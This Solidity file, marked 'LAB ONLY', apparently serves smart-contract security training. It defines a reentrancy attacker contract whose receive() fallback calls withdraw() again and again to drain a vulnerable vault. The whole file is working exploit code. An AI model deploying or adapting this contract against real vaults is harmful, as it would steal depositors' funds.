// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

/// @notice LAB ONLY. Attacker contract used against our own local vault.
contract ReentrancyAttacker {
    IVault public immutable vault;

    constructor(address _vault) {
        vault = IVault(_vault);
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "need 1 ether");
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}
